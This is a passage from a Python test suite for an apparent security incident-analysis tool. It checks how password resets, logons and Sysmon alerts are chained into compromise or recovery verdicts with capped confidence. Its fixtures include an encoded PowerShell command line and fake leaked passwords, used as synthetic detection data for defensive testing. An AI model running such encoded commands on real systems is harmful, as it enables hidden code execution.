            con.execute("INSERT INTO anom_run VALUES (?, 'app', 'log')", ("seeds/01_y/raw/app__log",))
            con.execute("INSERT INTO anom_run VALUES (?, 'win', 'sysmon')", ("seeds/01_y/raw/win__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"ry_cred", "seeds/01_y/raw/app__log", t0, "app", "log", "app07.example", "leak.secret",
                 "user=CORP\\user_y password=PreResetPass99! host=app07.example"),
            )
            # Pre-reset effect from another source connected ONLY to the earlier occurrence (t0 - 3600) < used_at (t0 + 300)
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"ry_pre_exec", "seeds/01_y/raw/win__sysmon", t0 - 3000.0, "win", "sysmon", "app07.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\user_y Computer=app07.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 4, ?, ?)", ("seeds/01_y/raw/win__sec", t0 - 3600.0, t0 + 300.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_y/raw/win__sysmon", t0 - 3000.0, t0 - 3000.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Y PreReset")
        snap = workspace.read(ed)
        # Stage C badge MUST be kept!
        self.assertTrue(
            ((snap.get("assessment") or {}).get("chains") or {}).get("post_reset_alerts"),
            "Stage C post-reset alert/badge MUST stay intact!",
        )
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        # Pre-reset effect stays its own 1-source chain; MUST NOT merge with post-reset logon into 2 sources!
        self.assertEqual(lead.get("independent_sources"), 1,
                         f"pre-reset effect on earlier occurrence must NOT merge with post-reset use: {beh}")
        self.assertFalse(str(lead.get("title") or "").lower().startswith("confirmed"))
        # Post-reset recovery MUST NOT be eliminated (stays unknown or benign, zero contradictions)!
        ro = behaviour.read_behaviour_ro(dbp)
        ben = next(e for e in ro["explanations"] if e["kind"] == "benign")
        self.assertNotIn("corroborated post-reset", str(ben.get("contradictions_json") or "").lower(),
                         f"pre-reset effect must NOT corroborate post-reset use: {ben}")
        rec_exps = [e for e in ro["explanations"] if e["kind"] == "recovery"]
        self.assertTrue(rec_exps, f"un-eliminated post-reset recovery explanation must be preserved: {ro['explanations']}")
        self.assertIn(rec_exps[0]["verdict"], ("unknown", "benign"),
                      f"post-reset recovery must stay unknown or benign (not eliminated): {rec_exps[0]}")
        self.assertEqual(json.loads(rec_exps[0]["contradictions_json"]), [])

    def test_43_1897z_post_reset_effect_reached_from_used_at_eliminates_recovery_v68(self):
        """18.97 (z + REPORT_VERSION 68): Control — exact same recurring logon B (t0-3600 and used_at=t0+300,
        reset at t0+60) as (y), except the other source's effect occurs at t0+420 (reached by a time-respecting
        path starting at used_at=t0+300). Recovery MUST be eliminated (Confirmed, 2 sources); REPORT_VERSION >= 68
        rejects stored v67."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace
        from app.services import workbench as wb

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "z_postreset"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"z_postreset","name":"Z PostReset"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_z"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700410000.0
        rows = [
            (t0 - 3600.0, "rz_pre", {
                "t": t0 - 3600.0, "sourcetype": "XmlWinEventLog:Security", "host": "app07.example",
                "target_host": "app07.example", "kind": "logon", "account": "CORP\\user_z",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.97", "src_ip": "198.51.100.97", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "", "raw": "",
            }),
            (t0 + 60.0, "rz_rst", {
                "t": t0 + 60.0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "account", "account": "CORP\\user_z",
                "target": "CORP", "code": "4724 0x0", "result": "success", "meaning": "password reset",
                "ip": "", "src_ip": "", "src_host": "", "os_user": "", "via": "", "logon_id": "", "raw": "",
            }),
            (t0 + 300.0, "rz_post", {
                "t": t0 + 300.0, "sourcetype": "XmlWinEventLog:Security", "host": "app07.example",
                "target_host": "app07.example", "kind": "logon", "account": "CORP\\user_z",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.97", "src_ip": "198.51.100.97", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_z/raw/win__sec", t0 - 3600.0, t0 + 300.0, len(rows), blob))
            con.execute("INSERT INTO anom_run VALUES (?, 'app', 'log')", ("seeds/01_z/raw/app__log",))
            con.execute("INSERT INTO anom_run VALUES (?, 'win', 'sysmon')", ("seeds/01_z/raw/win__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rz_cred", "seeds/01_z/raw/app__log", t0, "app", "log", "app07.example", "leak.secret",
                 "user=CORP\\user_z password=PostResetPass99! host=app07.example"),
            )
            # Post-reset effect reached by a time-respecting path starting at used_at (t0 + 300) -> t0 + 420!
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rz_post_exec", "seeds/01_z/raw/win__sysmon", t0 + 420.0, "win", "sysmon", "app07.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\user_z Computer=app07.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 4, ?, ?)", ("seeds/01_z/raw/win__sec", t0 - 3600.0, t0 + 300.0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_z/raw/win__sysmon", t0 + 420.0, t0 + 420.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Z PostReset")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(beh.get("verdict"), "lead")
        self.assertEqual(lead.get("kind"), "compromise")
        self.assertEqual(lead.get("independent_sources"), 2,
                         f"(z) time-respecting path from used_at to post-reset execution must yield 2 sources: {beh}")
        self.assertEqual(lead.get("confidence"), "strong")
        self.assertTrue(str(lead.get("title") or "").lower().startswith("confirmed"))
        ro = behaviour.read_behaviour_ro(dbp)
        ben = next(e for e in ro["explanations"] if e["kind"] == "benign")
        self.assertEqual(ben["verdict"], "eliminated")
        self.assertIn("corroborated post-reset", str(ben.get("contradictions_json") or "").lower())
        self.assertEqual([e for e in ro["explanations"] if e["kind"] == "recovery"], [])

        # REPORT_VERSION >= 68 rejects stored v67
        self.assertGreaterEqual(incident.REPORT_VERSION, 68)
        tmp_v67 = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_v67, True)
        inv_v67 = Path(tmp_v67) / "v67"
        ed_v67 = inv_v67 / "entities"
        ed_v67.mkdir(parents=True)
        published.path(ed_v67, "incident_report.html").write_text(
            '<!doctype html><meta name="voyager-report" content="67"><title>Old</title>' + (" " * 600) + "</html>",
            encoding="utf-8",
        )
        self.assertFalse(wb._report_is_valid_current(inv_v67, incident.REPORT_VERSION))


    def test_44_issue48_critical_coverage_gap_caps_confidence_unrelated_gap_does_not(self):
        """#48: when the stored evidence a chain's links and the competing explanations rest on was not fully read,
        confidence is capped at limited with a reason naming what could not be checked, in the lead and in every chain
        summary; the observed facts stay. A gap in a module the chain does not depend on does not cap."""
        from voyager.analyzers.incident import behaviour, coverage, temporal

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        ed.mkdir(parents=True)
        sqlite3.connect(ed / "mapper.db").close()
        t0 = 1700080000.0

        def obs(oid, kind, subj_typ, subj, host, source, t, ref):
            return {"obs_id": oid, "kind": kind, "subject_typ": subj_typ, "subject_val": subj,
                    "target_typ": "host", "target_val": host, "host": host, "source": source,
                    "time_kind": "point", "t0": t, "t1": t, "proof_refs": [ref], "outcome": temporal.OUTCOME_EFFECT}
        ev = {
            "anchor_id": "O1",
            "observations": [
                obs("O1", "exploit", "ip", "198.51.100.70", "web01.example", "web · access", t0, "hit:1"),
                obs("O2", "execution", "host", "web01.example", "web01.example", "sysmon · xml", t0 + 120.0, "hit:2"),
                # an unrelated effect on another host and source: its own chain
                obs("O3", "cred_access", "host", "db01.example", "db01.example", "audit · log", t0 + 600.0, "hit:3"),
            ],
            "aliases": [],
            "links": [
                {"link_id": "L_O1_O2", "from_obs": "O1", "to_obs": "O2", "edge_kind": "enables", "scope_kind": "host",
                 "shared_entity": "host:web01.example", "reason": "host pivot", "t0": t0 + 120.0, "t1": t0 + 120.0},
            ],
            "inference": {"hypotheses": {"O2": {"status": "confirmed", "hop_count": 1}}, "paths": [],
                          "post_reset_uses": [], "search_incomplete": False},
        }
        model = {"steps": [], "context": [], "creds": []}

        def run(cov):
            return behaviour.build_behaviour_and_hypotheses(ed, {"coverage": cov}, model, ev, {})

        # control: complete coverage keeps the rule table's levels
        done = run({})
        self.assertEqual(done["lead"]["confidence"], "strong")
        self.assertEqual([u["confidence"] for u in done["unrelated"]], ["moderate"])
        self.assertIn("confidence strong", done["status_line"])
        self.assertIn("coverage complete", done["status_line"])

        # critical: the stored evidence behind the links and the other explanations was not fully read
        failed = coverage.make("temporal_evidence", eligible=1, scanned=0, failed=1, status="failed",
                               reason="stored evidence could not be fully read")
        crit = run({"temporal_evidence": failed})
        lead = crit["lead"]
        self.assertEqual(lead["kind"], "compromise")
        self.assertEqual(lead["confidence"], "limited")
        self.assertIn("could not be checked", lead["confidence_reason"])
        self.assertEqual((lead["observed_effects"], lead["independent_sources"]), (2, 2))     # the facts stay
        self.assertEqual([u["confidence"] for u in crit["unrelated"]], ["limited"])
        self.assertIn("could not be checked", crit["unrelated"][0]["reason"])
        self.assertIn("confidence limited (", crit["status_line"])
        self.assertIn("coverage incomplete", crit["status_line"])
        self.assertEqual(crit["status_line"].count("could not be"), 1)                       # said once
        self.assertNotIn("Confirmed", crit["lead_line"] + lead["title"])
        rows = {e["kind"]: e for e in crit["explanations"]}
        self.assertEqual(rows["compromise"]["confidence"], "limited")
        self.assertEqual(rows["unrelated"]["confidence"], "limited")

        # unrelated gap: a module the chain does not depend on was not fully read -> no cap, coverage still said
        partial = coverage.make("http", eligible=5, scanned=3)
        side = run({"http": partial})
        self.assertEqual(side["lead"]["confidence"], "strong")
        self.assertEqual([u["confidence"] for u in side["unrelated"]], ["moderate"])
        self.assertIn("coverage partial", side["status_line"])


    def test_45_issue48_capped_benign_lead_keeps_the_critical_reason(self):
        """#48: test_05's legitimate unlock and test_22's periodic maintenance logon, replayed with the stored evidence
        not fully read: the benign lead is capped at limited and its reason (status line and stored explanation) names
        what could not be checked, never "no contradiction"; the unlock or schedule stays the lead fact and supporting
        context. A failure only to save the evidence leaves both as they were."""
        from voyager.analyzers.incident import behaviour, coverage

        read_fail = coverage.make("temporal_evidence", eligible=1, scanned=0, failed=1, status="failed",
                                  reason="stored evidence could not be fully read")
        save_only = coverage.make("temporal_evidence", eligible=1, scanned=1, failed=1, status="failed",
                                  reason="stored evidence could not be saved")
        cases = {
            "unlocked": lambda cov: (lambda r: (r[0], r[2]))(self._lock_case(True, cov)),
            "maintenance schedule": lambda cov: self._reset_maint_case(cov),
        }
        for fact, run in cases.items():
            with self.subTest(case=fact, coverage="read failure"):
                snap, dbp = run(read_fail)
                beh = snap.get("behaviour") or {}
                self.assertEqual(beh.get("verdict"), "benign", beh)
                self.assertEqual((beh.get("lead") or {}).get("confidence"), "limited")
                status = beh.get("status_line") or ""
                self.assertIn("confidence limited (", status)
                self.assertIn("could not be checked", status)
                self.assertNotIn("no contradiction", status)
                self.assertIn(fact[:6], (beh.get("lead_line") or "").lower())       # the lead fact stays
                ben = [e for e in behaviour.read_behaviour_ro(dbp)["explanations"] if e["kind"] == "benign"][0]
                self.assertEqual(ben["confidence"], "limited")
                self.assertIn("could not be checked", ben["confidence_reason"])
                self.assertNotIn("no contradiction", ben["confidence_reason"])
                self.assertIn(fact, ben["confidence_reason"])                               # as supporting context
            with self.subTest(case=fact, coverage="save only"):
                snap, dbp = run(save_only)
                beh = snap.get("behaviour") or {}
                self.assertEqual(beh.get("verdict"), "benign", beh)
                self.assertEqual((beh.get("lead") or {}).get("confidence"), "moderate")
                status = beh.get("status_line") or ""
                self.assertIn(fact, status)
                self.assertIn("no contradiction", status)
                self.assertNotIn("could not be checked", status)


if __name__ == "__main__":
    unittest.main()
